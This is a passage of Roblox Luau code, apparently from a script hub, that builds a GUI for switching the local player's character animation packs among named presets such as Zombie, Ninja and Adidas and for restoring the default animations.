		s(animate:FindFirstChild("run") and animate.run:FindFirstChild("RunAnim"), pack.run)
		s(animate:FindFirstChild("jump") and animate.jump:FindFirstChild("JumpAnim"), pack.jump)
		s(animate:FindFirstChild("fall") and animate.fall:FindFirstChild("FallAnim"), pack.fall)
		s(animate:FindFirstChild("climb") and animate.climb:FindFirstChild("ClimbAnim"), pack.climb)
		s(animate:FindFirstChild("swim") and animate.swim:FindFirstChild("Swim"), pack.swim)
		s(animate:FindFirstChild("swimidle") and animate.swimidle:FindFirstChild("SwimIdle"), pack.swimidle)
		for _, d in ipairs(animate:GetDescendants()) do
			if d:IsA("Animation") then
				local n = d.Name
				if n == "Animation1" and pack.idle1 then pcall(function() d.AnimationId = pack.idle1 end)
				elseif n == "Animation2" and pack.idle2 then pcall(function() d.AnimationId = pack.idle2 end)
				elseif n == "WalkAnim" and pack.walk then pcall(function() d.AnimationId = pack.walk end)
				elseif n == "RunAnim" and pack.run then pcall(function() d.AnimationId = pack.run end)
				elseif n == "JumpAnim" and pack.jump then pcall(function() d.AnimationId = pack.jump end)
				elseif n == "FallAnim" and pack.fall then pcall(function() d.AnimationId = pack.fall end)
				elseif n == "ClimbAnim" and pack.climb then pcall(function() d.AnimationId = pack.climb end)
				elseif n == "Swim" and pack.swim then pcall(function() d.AnimationId = pack.swim end)
				elseif n == "SwimIdle" and pack.swimidle then pcall(function() d.AnimationId = pack.swimidle end)
				end
			end
		end
	end
	local function forceRefreshAnims(char)
		if not char then return end
		local hum = char:FindFirstChildOfClass("Humanoid")
		if not hum then return end
		for _, track in ipairs(hum:GetPlayingAnimationTracks()) do
			pcall(function() track:Stop(0) end)
		end
		local animate = char:FindFirstChild("Animate")
		if animate then
			pcall(function()
				animate.Disabled = true
				task.defer(function()
					if animate and animate.Parent then animate.Disabled = false end
				end)
			end)
		end
		pcall(function()
			if hum:GetState() ~= Enum.HumanoidStateType.Dead then
				hum:ChangeState(Enum.HumanoidStateType.Running)
			end
		end)
	end
	local ANIM_DEFAULTS_R15 = {
		idle1 = "http://www.roblox.com/asset/?id=507766666", idle2 = "http://www.roblox.com/asset/?id=507766951",
		walk = "http://www.roblox.com/asset/?id=507777826", run = "http://www.roblox.com/asset/?id=507767714",
		jump = "http://www.roblox.com/asset/?id=507765000", fall = "http://www.roblox.com/asset/?id=507767968",
		climb = "http://www.roblox.com/asset/?id=507765644", swim = "http://www.roblox.com/asset/?id=507784897",
		swimidle = "http://www.roblox.com/asset/?id=507785072",
	}
	local ANIM_DEFAULTS_R6 = {
		idle1 = "http://www.roblox.com/asset/?id=180435571", idle2 = "http://www.roblox.com/asset/?id=180435792",
		walk = "http://www.roblox.com/asset/?id=180426354", run = "http://www.roblox.com/asset/?id=180426354",
		jump = "http://www.roblox.com/asset/?id=125750702", fall = "http://www.roblox.com/asset/?id=180436148",
		climb = "http://www.roblox.com/asset/?id=180436334", swim = "http://www.roblox.com/asset/?id=180426354",
		swimidle = "http://www.roblox.com/asset/?id=180435571",
	}
	local function getRestoreIds(char)
		local hum = char and char:FindFirstChildOfClass("Humanoid")
		local r6 = hum and hum.RigType == Enum.HumanoidRigType.R6
		local out = {}
		for k, v in pairs(r6 and ANIM_DEFAULTS_R6 or ANIM_DEFAULTS_R15) do out[k] = v end
		local o = originalTryardAnims
		if o and not isPackAnim(o.walk) and not isPackAnim(o.idle1) and not isPackAnim(o.run) then
			for k, v in pairs(o) do if v then out[k] = v end end
		end
		return out
	end
	local function applyAnimPack(packName)
		currentAnimPack = packName or "Off"
		_G.__ExoticAnimationPackPreset = currentAnimPack
		_G.__ExoticAnimationPreset = currentAnimPack
		if animSelectorLabel then animSelectorLabel.Text = currentAnimPack end
		if setAnimPackVisual then pcall(setAnimPackVisual, currentAnimPack) end
		if tryardHeartbeatConn then
			pcall(function() tryardHeartbeatConn:Disconnect() end)
			tryardHeartbeatConn = nil
		end
		local char = Player.Character
		local animate = char and char:FindFirstChild("Animate")
		if currentAnimPack == "Off" then
			if animate then
				local restore = getRestoreIds(char)
				writePackIds(animate, restore)
				forceRefreshAnims(char)
				task.delay(0.12, function()
					if currentAnimPack ~= "Off" then return end
					local c = Player.Character
					local a = c and c:FindFirstChild("Animate")
					if a then writePackIds(a, getRestoreIds(c)); forceRefreshAnims(c) end
				end)
				task.delay(0.45, function()
					if currentAnimPack ~= "Off" then return end
					local c = Player.Character
					local a = c and c:FindFirstChild("Animate")
					if a then writePackIds(a, getRestoreIds(c)) end
				end)
			end
			return
		end
		local pack = ANIM_PACKS[currentAnimPack]
		if not pack then return end
		if animate then
			writePackIds(animate, pack)
			forceRefreshAnims(char)
		end
		local packRef = pack
		local packNameRef = currentAnimPack
		tryardHeartbeatConn = RunService.Heartbeat:Connect(function()
			if currentAnimPack ~= packNameRef then return end
			local c = Player.Character
			if not c then return end
			local a = c:FindFirstChild("Animate")
			if not a then return end
			writePackIds(a, packRef)
		end)
		if type(_G.__ExoticTrackConn) == "function" then
			pcall(_G.__ExoticTrackConn, tryardHeartbeatConn)
		end
	end
	local function startAnimPack(packName)
		packName = tostring(packName or "Off")
		if packName ~= "Off" and not ANIM_PACKS[packName] then
			packName = "Off"
		end
		local char = Player.Character
		if char then
			saveOriginalAnims(char)
		end
		applyAnimPack(packName)
		currentAnimPack = packName
		_G.__ExoticAnimationPackPreset = packName
		for i, name in ipairs(ANIM_PACK_ORDER) do
			if name == packName then
				_G.__ExoticAnimationPackIndex = i
				break
			end
		end
		task.delay(0.15, function()
			if currentAnimPack ~= packName then return end
			local c = Player.Character
			local a = c and c:FindFirstChild("Animate")
			local pack = ANIM_PACKS[packName]
			if a and pack then
				writePackIds(a, pack)
				forceRefreshAnims(c)
			end
		end)
		pcall(function() if type(saveConfig) == "function" then saveConfig() end end)
	end
	local function stopAnimPack()
		currentAnimPack = "Off"
		_G.__ExoticAnimationPackIndex = 1
		_G.__ExoticAnimationPackPreset = "Off"
		if animSelectorLabel then animSelectorLabel.Text = "Off" end
		applyAnimPack("Off")
		pcall(function() if type(saveConfig) == "function" then saveConfig() end end)
	end
	_G.__ExoticSetAnimPack = function(indexOrName)
		if type(indexOrName) == "number" then
			local idx = math.clamp(math.floor(indexOrName), 1, #ANIM_PACK_ORDER)
			local name = ANIM_PACK_ORDER[idx] or "Off"
			if name == "Off" then stopAnimPack() else startAnimPack(name) end
			return
		end
		local name = tostring(indexOrName or "Off")
		if name == "Off" or name == "NONE" or name == "none" or not ANIM_PACKS[name] then
			stopAnimPack()
		else
			startAnimPack(name)
		end
	end
	_G.__ExoticReloadCustomAnimPack = function() end
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function(newChar)
		task.spawn(function()
			pcall(function() newChar:WaitForChild("Humanoid", 5) end)
			pcall(function() newChar:WaitForChild("Animate", 3) end)
			task.wait(0.3)
			if currentAnimPack and currentAnimPack ~= "Off" then
				startAnimPack(currentAnimPack)
			end
		end)
	end))
	if currentAnimPack ~= "Off" then
		local char = Player.Character
		if char then
			task.spawn(function()
				pcall(function() char:WaitForChild("Animate", 3) end)
				startAnimPack(currentAnimPack)
			end)
		end
	end
	local host = nil
	pcall(function()
		if animationsSection and animationsSection.Parent then host = animationsSection end
	end)
	if not host then
		pcall(function()
			if panelsPanel and panelsPanel.Parent then host = panelsPanel end
		end)
	end
	if host then
		local animSection = Instance.new("Frame")
		animSection.Name = "AnimPackSection"
		animSection.Size = UDim2.new(1, -10, 0, 70)
		animSection.BackgroundTransparency = 1
		animSection.Parent = host
		local titleLabel = Instance.new("TextLabel", animSection)
		titleLabel.Size = UDim2.new(1, -100, 0, 22)
		titleLabel.Position = UDim2.new(0, 50, 0, 6)
		titleLabel.BackgroundTransparency = 1
		titleLabel.Text = currentAnimPack
		titleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
		titleLabel.Font = Enum.Font.FredokaOne
		titleLabel.TextSize = 12
		titleLabel.TextXAlignment = Enum.TextXAlignment.Center
		animSelectorLabel = titleLabel
		local leftBtn = Instance.new("TextButton", animSection)
		leftBtn.Size = UDim2.new(0, 28, 0, 22)
		leftBtn.Position = UDim2.new(0, 8, 0, 6)
		leftBtn.BackgroundColor3 = Color3.fromRGB(30, 30, 40)
		leftBtn.Text = "<"
		leftBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
		leftBtn.Font = Enum.Font.FredokaOne
		leftBtn.TextSize = 12
		leftBtn.AutoButtonColor = false
		Instance.new("UICorner", leftBtn).CornerRadius = UDim.new(0, 6)
		local rightBtn = Instance.new("TextButton", animSection)
		rightBtn.Size = UDim2.new(0, 28, 0, 22)
		rightBtn.Position = UDim2.new(1, -36, 0, 6)
		rightBtn.BackgroundColor3 = Color3.fromRGB(30, 30, 40)
		rightBtn.Text = ">"
		rightBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
		rightBtn.Font = Enum.Font.FredokaOne
		rightBtn.TextSize = 12
		rightBtn.AutoButtonColor = false
		Instance.new("UICorner", rightBtn).CornerRadius = UDim.new(0, 6)
		local function changePreset(delta)
			local idx = 1
			for i, name in ipairs(ANIM_PACK_ORDER) do
				if name == currentAnimPack then idx = i; break end
			end
			local newIdx = idx + delta
			if newIdx < 1 then newIdx = #ANIM_PACK_ORDER end
			if newIdx > #ANIM_PACK_ORDER then newIdx = 1 end
			_G.__ExoticSetAnimPack(ANIM_PACK_ORDER[newIdx])
			titleLabel.Text = ANIM_PACK_ORDER[newIdx]
		end
		leftBtn.MouseButton1Click:Connect(function() changePreset(-1) end)
		rightBtn.MouseButton1Click:Connect(function() changePreset(1) end)
		local toggleBtn = Instance.new("TextButton", animSection)
		toggleBtn.Size = UDim2.new(0, 64, 0, 22)
		toggleBtn.Position = UDim2.new(0.5, -32, 0, 36)
		toggleBtn.BackgroundColor3 = (currentAnimPack ~= "Off") and Color3.fromRGB(82, 140, 220) or Color3.fromRGB(52, 58, 68)
		toggleBtn.Text = (currentAnimPack ~= "Off") and "ON" or "OFF"
		toggleBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
		toggleBtn.Font = Enum.Font.FredokaOne
		toggleBtn.TextSize = 11
		toggleBtn.AutoButtonColor = false
		Instance.new("UICorner", toggleBtn).CornerRadius = UDim.new(0, 6)
		toggleBtn.MouseButton1Click:Connect(function()
			if currentAnimPack ~= "Off" then
				stopAnimPack()
				toggleBtn.Text = "OFF"
				toggleBtn.BackgroundColor3 = Color3.fromRGB(52, 58, 68)
				titleLabel.Text = "Off"
			else
				startAnimPack("Zombie")
				toggleBtn.Text = "ON"
				toggleBtn.BackgroundColor3 = Color3.fromRGB(82, 140, 220)
				titleLabel.Text = "Zombie"
			end
		end)
		setAnimPackVisual = function(name)
			titleLabel.Text = tostring(name or currentAnimPack)
			local on = (tostring(name or currentAnimPack) ~= "Off")
			toggleBtn.Text = on and "ON" or "OFF"
			toggleBtn.BackgroundColor3 = on and Color3.fromRGB(82, 140, 220) or Color3.fromRGB(52, 58, 68)
		end
	end
	end)()
	local toggleUiRow = Instance.new("Frame", panelsPanel)
	toggleUiRow.Size = UDim2.new(1, -18, 0, 28)
	toggleUiRow.Position = UDim2.new(0, 9, 0, 10)
	toggleUiRow.BackgroundTransparency = 1
	toggleUiRow.Visible = true
	local toggleUiLabel = Instance.new("TextLabel", toggleUiRow)
	toggleUiLabel.Size = UDim2.new(1, -50, 0, 32)
	toggleUiLabel.Position = UDim2.new(0, 0, 0, 2)
	toggleUiLabel.BackgroundTransparency = 1
	toggleUiLabel.Text = "Toggle UI"
	toggleUiLabel.TextColor3 = Color3.fromRGB(40, 80, 150)
	toggleUiLabel.TextSize = 10
	toggleUiLabel.Font = Enum.Font.FredokaOne
	toggleUiLabel.TextXAlignment = Enum.TextXAlignment.Left
	toggleUiLabel.TextYAlignment = Enum.TextYAlignment.Center
	local toggleUiBindBtn = Instance.new("TextButton", toggleUiRow)
	toggleUiBindBtn.Size = UDim2.new(0, 40, 0, 20)
	toggleUiBindBtn.Position = UDim2.new(1, -48, 0.5, -10)
	toggleUiBindBtn.BackgroundColor3 = Color3.fromRGB(30,30,38)
	toggleUiBindBtn.BackgroundTransparency = 0.15
	toggleUiBindBtn.BorderSizePixel = 0
	toggleUiBindBtn.Text = FeatureKeybinds["Toggle UI"] and _L.keybindDisplayName(FeatureKeybinds["Toggle UI"]) or "-"
	toggleUiBindBtn.TextColor3 = Color3.fromRGB(225,238,255)
	toggleUiBindBtn.TextSize = 9
	toggleUiBindBtn.Font = Enum.Font.FredokaOne
	toggleUiBindBtn.AutoButtonColor = false
	Instance.new("UICorner", toggleUiBindBtn).CornerRadius = UDim.new(0, 4)
	local toggleUiStroke = Instance.new("UIStroke", toggleUiBindBtn)
	toggleUiStroke.Color = Color3.fromRGB(255,255,255)
	toggleUiStroke.Thickness = 1
	toggleUiStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	connectBtn(toggleUiBindBtn, function()
	if listeningBindBtn then
	listeningBindBtn.BackgroundColor3 = Color3.fromRGB(25, 25, 30)
	listeningBindBtn.BackgroundTransparency = 1
	listeningBindBtn.Text = "-"
	end
	listeningBindBtn = toggleUiBindBtn
	_L.listeningFeature = "Toggle UI"
	toggleUiBindBtn.Text = "..."
	toggleUiBindBtn.BackgroundColor3 = Color3.fromRGB(4, 18, 42)
	toggleUiBindBtn.BackgroundTransparency = 0
	end)
	table.insert(_L._allBindBtns, toggleUiBindBtn); if _G.__ExoticRealMobile then toggleUiBindBtn.Visible = false end
	if toggleVisualUpdaters["Toggle UI"] == nil then
	toggleVisualUpdaters["Toggle UI"] = function()
	toggleUiBindBtn.Text = FeatureKeybinds["Toggle UI"] and _L.keybindDisplayName(FeatureKeybinds["Toggle UI"]) or "-"
	toggleUiBindBtn.BackgroundColor3 = Color3.fromRGB(30,30,38)
	toggleUiBindBtn.BackgroundTransparency = 0.15
	toggleUiBindBtn.TextColor3 = Color3.fromRGB(225,238,255)
	end
	end
	end
	local animationsSection = makeUraniumSection(tabPages.Visuals, "ANIMATIONS")
	local animationPresetOrder = {
	"Adidas Sports",
	"Adidas Community",
	"Adidas Aura",
	"Wicked Popular",
	"Elder",
	"Zombie",
	"Mage",
	"Catwalk Glam",
	"Astronaut",
	'Wicked "Dancing Through Life"',
	"Werewolf",
	"Superhero",
	"Toy",
	"No Boundaries",
	"NFL",
	"Amazon Unboxed",
	"Vampire",
	"Ninja",
	"Robot",
	"Levitation",
	"Stylish",
	"Bubbly",
	"Cartoon",
	}
	local animationPresets = {
	["Adidas Sports"]               = {WalkAnim=18537392113, RunAnim=18537384940, JumpAnim=18537380791, FallAnim=18537367238, SwimIdle=18537387180, Swim=18537389531, Animation1=18537376492, Animation2=18537371272, ClimbAnim=18537363391},
	["Adidas Community"]            = {WalkAnim=122150855457006, RunAnim=82598234841035, JumpAnim=75290611992385, FallAnim=98600215928904, SwimIdle=109346520324160, Swim=133308483266208, Animation1=122257458498464, Animation2=102357151005774, ClimbAnim=88763136693023},
	["Adidas Aura"]                 = {WalkAnim=83842218823011, RunAnim=118320322718866, JumpAnim=109996626521204, FallAnim=95603166884636, SwimIdle=94922130551805, Swim=134530128383903, Animation1=110211186840347, Animation2=114191137265065, ClimbAnim=97824616490448},
	["Wicked Popular"]              = {WalkAnim=92072849924640, RunAnim=72301599441680, JumpAnim=104325245285198, FallAnim=121152442762481, Animation1=118832222982049, ClimbAnim=131326830509784, SwimIdle=113199415118199, Swim=99384245425157, Animation2=76049494037641},
	["Elder"]                       = {WalkAnim=10921111375, RunAnim=10921104374, JumpAnim=10921107367, FallAnim=10921105765, SwimIdle=10921110146, Swim=10921108971, ClimbAnim=10921100400, Animation1=10921101664, Animation2=10921102574},
	["Zombie"]                      = {WalkAnim=10921355261, RunAnim=616163682, JumpAnim=10921351278, FallAnim=10921350320, SwimIdle=10921353442, Swim=10921352344, Animation1=10921344533, Animation2=10921345304, ClimbAnim=10921343576},
	["Mage"]                        = {WalkAnim=10921152678, RunAnim=10921148209, JumpAnim=10921149743, FallAnim=10921148939, SwimIdle=10921151661, Swim=10921150788, ClimbAnim=10921143404, Animation1=10921144709, Animation2=10921145797},
	["Catwalk Glam"]                = {WalkAnim=109168724482748, RunAnim=81024476153754, JumpAnim=116936326516985, FallAnim=92294537340807, SwimIdle=98854111361360, Swim=134591743181628, ClimbAnim=119377220967554, Animation1=133806214992291, Animation2=94970088341563},
	["Astronaut"]                   = {WalkAnim=10921046031, RunAnim=10921039308, JumpAnim=10921042494, FallAnim=10921040576, SwimIdle=10921045006, Swim=10921044000, ClimbAnim=10921032124, Animation1=10921034824, Animation2=10921036806},
	["Wicked \"Dancing Through Life\""] = {WalkAnim=73718308412641, RunAnim=135515454877967, JumpAnim=78508480717326, FallAnim=78147885297412, SwimIdle=129183123083281, Swim=110657013921774, ClimbAnim=129447497744818, Animation1=92849173543269, Animation2=132238900951109},
	["Werewolf"]                    = {WalkAnim=10921342074, RunAnim=10921336997, FallAnim=10921337907, SwimIdle=10921341319, Swim=10921340419, ClimbAnim=10921329322, Animation1=10921330408, Animation2=10921333667},
	["Superhero"]                   = {WalkAnim=10921298616, RunAnim=10921291831, JumpAnim=10921294559, FallAnim=10921293373, SwimIdle=10921297391, Swim=10921295495, ClimbAnim=10921286911, Animation1=10921288909, Animation2=10921290167},
	["Toy"]                         = {WalkAnim=10921312010, RunAnim=10921306285, JumpAnim=10921308158, FallAnim=10921307241, SwimIdle=10921310341, Swim=10921309319, ClimbAnim=10921300839, Animation1=10921301576},
	["No Boundaries"]               = {WalkAnim=18747074203, RunAnim=18747070484, JumpAnim=18747069148, FallAnim=18747062535, SwimIdle=18747071682, Swim=18747073181, ClimbAnim=18747060903, Animation1=18747067405, Animation2=18747063918},
	["NFL"]                         = {WalkAnim=110358958299415, RunAnim=117333533048078, JumpAnim=119846112151352, FallAnim=129773241321032, SwimIdle=79090109939093, Swim=132697394189921, ClimbAnim=134630013742019, Animation1=92080889861410, Animation2=74451233229259},
	["Amazon Unboxed"]              = {WalkAnim=90478085024465, RunAnim=134824450619865, JumpAnim=121454505477205, FallAnim=94788218468396, SwimIdle=129126268464847, Swim=105962919001086, ClimbAnim=121145883950231, Animation1=98281136301627},
	["Vampire"]                     = {WalkAnim=10921326949, RunAnim=10921320299, JumpAnim=10921322186, FallAnim=10921321317, SwimIdle=10921325443, Swim=10921324408, ClimbAnim=10921314188, Animation1=10921315373},
	["Ninja"]                       = {RunAnim=656118852, WalkAnim=656121766, JumpAnim=656117878, FallAnim=656115606, Swim=656119721, SwimIdle=656121397, ClimbAnim=656114359, Idle={656117400,656118341,886742569}},
	["Robot"]                       = {RunAnim=616091570, WalkAnim=616095330, JumpAnim=616090535, FallAnim=616087089, Swim=616092998, SwimIdle=616094091, ClimbAnim=616086039, Idle={616088211,616089559,885531463}},
	["Levitation"]                  = {RunAnim=616010382, WalkAnim=616013216, JumpAnim=616008936, FallAnim=616005863, Swim=616011509, SwimIdle=616012453, ClimbAnim=616003713, Idle={616006778,616008087,886862142}},
	["Stylish"]                     = {RunAnim=616140816, WalkAnim=616146177, JumpAnim=616139451, FallAnim=616134815, Swim=616143378, SwimIdle=616144772, ClimbAnim=616133594, Idle={616136790,616138447,886888594}},
	["Bubbly"]                      = {RunAnim=910025107, WalkAnim=910034870, JumpAnim=910016857, FallAnim=910001910, Swim=910028158, SwimIdle=910030921, ClimbAnim=909997997, Idle={910004836,910009958,1018536639}},
	["Cartoon"]                     = {RunAnim=742638842, WalkAnim=742640026, JumpAnim=742637942, FallAnim=742637151, Swim=742639220, SwimIdle=742639812, ClimbAnim=742636889, Idle={742637544,742638445,885477856}},
	}
	_G.__ExoticNamedAnimationPresets = animationPresets
	_G.__ExoticNamedAnimationOrder = animationPresetOrder
	local animationPropertyOrder = {"idle1", "idle2", "walk", "run", "jump", "fall", "climb", "swim", "swimidle"}
	local animationPropertyLabels = {
	idle1 = "Idle 1",
	idle2 = "Idle 2",
	walk = "Walk",
	run = "Run",
	jump = "Jump",
	fall = "Fall",
	climb = "Climb",
	swim = "Swim",
	swimidle = "Swim Idle",
	}
	local function normalizeAnimValue(value)
	if not value then return nil end
	if type(value) == "number" then
	return "rbxassetid://" .. tostring(value)
	end
	if type(value) == "string" then
	local trimmed = string.gsub(value, "^%s+", "")
	trimmed = string.gsub(trimmed, "%s+$", "")
	if trimmed == "" then return nil end
	if string.sub(trimmed, 1, 11) == "rbxassetid://" then return trimmed end
	if string.match(trimmed, "^%d+$") then return "rbxassetid://" .. trimmed end
	return trimmed
	end
	return nil
	end
	local function buildAnimPackFromPreset(preset)
	local idle = preset and preset.Idle
	return {
	idle1 = normalizeAnimValue(preset and (preset.Animation1 or (idle and idle[1]))),
	idle2 = normalizeAnimValue(preset and (preset.Animation2 or (idle and idle[2]))),
	walk = normalizeAnimValue(preset and (preset.WalkAnim or preset.Walk)),
	run = normalizeAnimValue(preset and (preset.RunAnim or preset.Run)),
	jump = normalizeAnimValue(preset and (preset.JumpAnim or preset.Jump)),
	fall = normalizeAnimValue(preset and (preset.FallAnim or preset.Fall)),
	climb = normalizeAnimValue(preset and (preset.ClimbAnim or preset.Climb)),
	swim = normalizeAnimValue(preset and (preset.Swim or preset.SwimAnim)),
	swimidle = normalizeAnimValue(preset and (preset.SwimIdle or preset.SwimIdleAnim)),
	}
	end
	local animationFieldRefs = {}
	local Anims = {
	idle1    = "rbxassetid://133806214992291",
	idle2    = "rbxassetid://94970088341563",
	walk     = "rbxassetid://707897309",
	run      = "rbxassetid://707861613",
	jump     = "rbxassetid://116936326516985",
	fall     = "rbxassetid://116936326516985",
	climb    = "rbxassetid://116936326516985",
	swim     = "rbxassetid://116936326516985",
	swimidle = "rbxassetid://116936326516985",
	}
	_G.__ExoticHub_Anims = Anims
	local _animOriginals = _G.__ExoticUraniumAnimOriginals
	if type(_animOriginals) ~= "table" then
		_animOriginals = setmetatable({}, { __mode = "k" })
		_G.__ExoticUraniumAnimOriginals = _animOriginals
	end
	local function getUraniumAnimTargets(character)
		if not character then return nil, nil end
		local animate = character:FindFirstChild("Animate")
		if not animate then return nil, nil end
		local idle = animate:FindFirstChild("idle")
		local walk = animate:FindFirstChild("walk")
		local run = animate:FindFirstChild("run")
		local jump = animate:FindFirstChild("jump")
		local fall = animate:FindFirstChild("fall")
		local climb = animate:FindFirstChild("climb")
		local swim = animate:FindFirstChild("swim")
		local swimIdle = animate:FindFirstChild("swimidle")
		local targets = {
			idle1 = idle and idle:FindFirstChild("Animation1"),
			idle2 = idle and idle:FindFirstChild("Animation2"),
			walk = walk and walk:FindFirstChild("WalkAnim"),
			run = run and run:FindFirstChild("RunAnim"),
			jump = jump and jump:FindFirstChild("JumpAnim"),
			fall = fall and fall:FindFirstChild("FallAnim"),
			climb = climb and climb:FindFirstChild("ClimbAnim"),
			swim = swim and swim:FindFirstChild("Swim"),
			swimidle = swimIdle and swimIdle:FindFirstChild("SwimIdle"),
		}
		return animate, targets
	end
	local function saveOriginalAnims(character)
		character = character or Player.Character
		if not character then return end
		local _, targets = getUraniumAnimTargets(character)
		if not targets then return end
		local saved = _animOriginals[character]
		if type(saved) ~= "table" then saved = {}; _animOriginals[character] = saved end
		for slot, target in pairs(targets) do
			if target and saved[slot] == nil then
				local ok, id = pcall(function() return target.AnimationId end)
				if ok then saved[slot] = id end
			end
		end
	end
	local function applyAnimPack(character)
		character = character or Player.Character
		if not character then return false end
		local animate, targets = getUraniumAnimTargets(character)
		if not targets then return false end
		saveOriginalAnims(character)
		pcall(function() if animate then animate.Disabled = false end end)
		local values = {
			idle1 = Anims.idle1, idle2 = Anims.idle2,
			walk = Anims.walk, run = Anims.run,
			jump = Anims.jump, fall = Anims.fall,
			climb = Anims.climb, swim = Anims.swim, swimidle = Anims.swimidle,
		}
		for slot, id in pairs(values) do
			local target = targets[slot]
			if target and id and tostring(id) ~= "" then
				pcall(function() target.AnimationId = id end)
			end
		end
		local humanoid = character:FindFirstChildOfClass("Humanoid")
		if humanoid then
			for _, track in ipairs(humanoid:GetPlayingAnimationTracks()) do
				pcall(function() track:Stop(0) end)
			end
		end
		return true
	end
	local function restoreUraniumAnims(character)
		character = character or Player.Character
		if not character then return end
		local _, targets = getUraniumAnimTargets(character)
		if not targets then return end
		local saved = _animOriginals[character]
		if type(saved) == "table" then
			for slot, target in pairs(targets) do
				if target and saved[slot] ~= nil then
					pcall(function() target.AnimationId = saved[slot] end)
				end
			end
		end
		local humanoid = character:FindFirstChildOfClass("Humanoid")
		if humanoid then
			for _, track in ipairs(humanoid:GetPlayingAnimationTracks()) do
				pcall(function() track:Stop(0) end)
			end
		end
	end
	local animIdToName = {}
	local animNameToId = {}
	for presetName, preset in pairs(animationPresets) do
	local pack = buildAnimPackFromPreset(preset)
	for _, key in ipairs(animationPropertyOrder) do
	local id = pack[key]
	if id then
	local nm = presetName .. " " .. animationPropertyLabels[key]
	if not animNameToId[nm] then
	animNameToId[nm] = id
	animIdToName[id] = nm
	end
	end
	end
	end
	local function animDisplayName(id)
	if not id then return "" end
	if id == "rbxassetid://" then return "Custom" end
	return animIdToName[id] or id
	end
	local slotAnimationList = {}
	for _, key in ipairs(animationPropertyOrder) do slotAnimationList[key] = {} end
	for _, presetName in ipairs(animationPresetOrder) do
	local preset = animationPresets[presetName]
	if preset then
	local pack = buildAnimPackFromPreset(preset)
	for _, key in ipairs(animationPropertyOrder) do
	local id = pack[key]
	if id and not table.find(slotAnimationList[key], id) then
	table.insert(slotAnimationList[key], id)
	end
	end
	end
	end
	local function cycleSlotAnimation(key, box)
	local list = slotAnimationList[key]
	if not list or not box then return end
	local currentId = Anims[key]
	local nextIndex = 1
	for i, id in ipairs(list) do
	if id == currentId then
	nextIndex = i % #list + 1
	break
	end
	end
	Anims[key] = list[nextIndex]
	box.Text = animDisplayName(list[nextIndex])
	saveConfig()
	if toggleStates["Animations"] then
	local char = Player.Character
	if char then
	saveOriginalAnims(char)
	applyAnimPack(char)
	end
	end
	end
	local selectedAnimationPresetName = animationPresetOrder[1]
	do
		local saved = tostring(_G.__ExoticAnimationPreset or "")
		for _, name in ipairs(animationPresetOrder) do
			if name == saved then selectedAnimationPresetName = name break end
		end
	end
	local function applyAnimationPreset(name)
	local preset = animationPresets[name]
	if not preset then return end
	local pack = buildAnimPackFromPreset(preset)
	selectedAnimationPresetName = name
	_G.__ExoticAnimationPreset = name
	Anims.idle1 = pack.idle1 or Anims.idle1
	Anims.idle2 = pack.idle2 or Anims.idle2
	Anims.walk = pack.walk or Anims.walk
	Anims.run = pack.run or Anims.run
	Anims.jump = pack.jump or Anims.jump
	Anims.fall = pack.fall or Anims.fall
	Anims.climb = pack.climb or Anims.climb
	Anims.swim = pack.swim or Anims.swim
	Anims.swimidle = pack.swimidle or Anims.swimidle
	if toggleStates["Animations"] then
	local char = Player.Character
	if char then
	saveOriginalAnims(char)
	applyAnimPack(char)
	end
	end
	end
	local function loadAnimationPresetIntoFields(name)
	local preset = animationPresets[name]
	if not preset then return end
	local pack = buildAnimPackFromPreset(preset)
	for _, key in ipairs(animationPropertyOrder) do
	local box = animationFieldRefs[key]
	if box then
	local value = pack[key] or ""
	box.Text = animDisplayName(value)
	end
	end
	applyAnimationPreset(name)
	end
	makeToggleNoKeybind(animationsSection, "Animations (Master)", "Animations")
	FeaturePostToggle["Animations"] = function(active)
	active = active == true
	toggleStates["Animations"] = active
	if active then
		local char = Player.Character
		if char then
			saveOriginalAnims(char)
			applyAnimPack(char)
		end
	else
		restoreUraniumAnims(Player.Character)
	end
	saveConfig()
	end
	local presetButton = Instance.new("TextButton", animationsSection)
	presetButton.Size = UDim2.new(1, 0, 0, 34)
	presetButton.BackgroundColor3 = Color3.fromRGB(22, 22, 28)
	presetButton.BorderSizePixel = 0
	presetButton.Text = "Preset: " .. selectedAnimationPresetName
	presetButton.TextColor3 = Color3.fromRGB(255, 255, 255)
	presetButton.TextSize = 11
	presetButton.Font = Enum.Font.FredokaOne
	presetButton.AutoButtonColor = false
	Instance.new("UICorner", presetButton).CornerRadius = UDim.new(0, 8)
	connectBtn(presetButton, function()
	local currentIndex = 1
	for i, name in ipairs(animationPresetOrder) do
	if name == selectedAnimationPresetName then
	currentIndex = i
	break
	end
	end
	local nextIndex = currentIndex + 1
	if nextIndex > #animationPresetOrder then nextIndex = 1 end
	local nextName = animationPresetOrder[nextIndex]
	presetButton.Text = "Preset: " .. nextName
	loadAnimationPresetIntoFields(nextName)
	saveConfig()
	end)
	local fieldsContainer = Instance.new("Frame", animationsSection)
	fieldsContainer.Size = UDim2.new(1, -2, 0, 0)
	fieldsContainer.BackgroundTransparency = 1
	fieldsContainer.ClipsDescendants = false
	local fieldLayout = Instance.new("UIListLayout", fieldsContainer)
	fieldLayout.Padding = UDim.new(0, 6)
	fieldLayout.SortOrder = Enum.SortOrder.LayoutOrder
	fieldLayout:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
	fieldsContainer.Size = UDim2.new(1, -2, 0, fieldLayout.AbsoluteContentSize.Y)
	end)
	for _, key in ipairs(animationPropertyOrder) do
	local row = Instance.new("Frame", fieldsContainer)
	row.Size = UDim2.new(1, 0, 0, 30)
	row.BackgroundColor3 = Color3.fromRGB(16, 16, 20)
	row.BackgroundTransparency = 0.25
	row.BorderSizePixel = 0
	Instance.new("UICorner", row).CornerRadius = UDim.new(0, 8)
	local label = Instance.new("TextLabel", row)
	label.Size = UDim2.new(0.48, 0, 1, 0)
	label.Position = UDim2.new(0, 8, 0, 0)
	label.BackgroundTransparency = 1
	label.Text = animationPropertyLabels[key]
	label.TextColor3 = Color3.fromRGB(220, 220, 230)
	label.TextSize = 11
	label.Font = Enum.Font.FredokaOne
	label.TextXAlignment = Enum.TextXAlignment.Left
	local input = Instance.new("TextButton", row)
	input.Size = UDim2.new(0.5, -10, 0, 20)
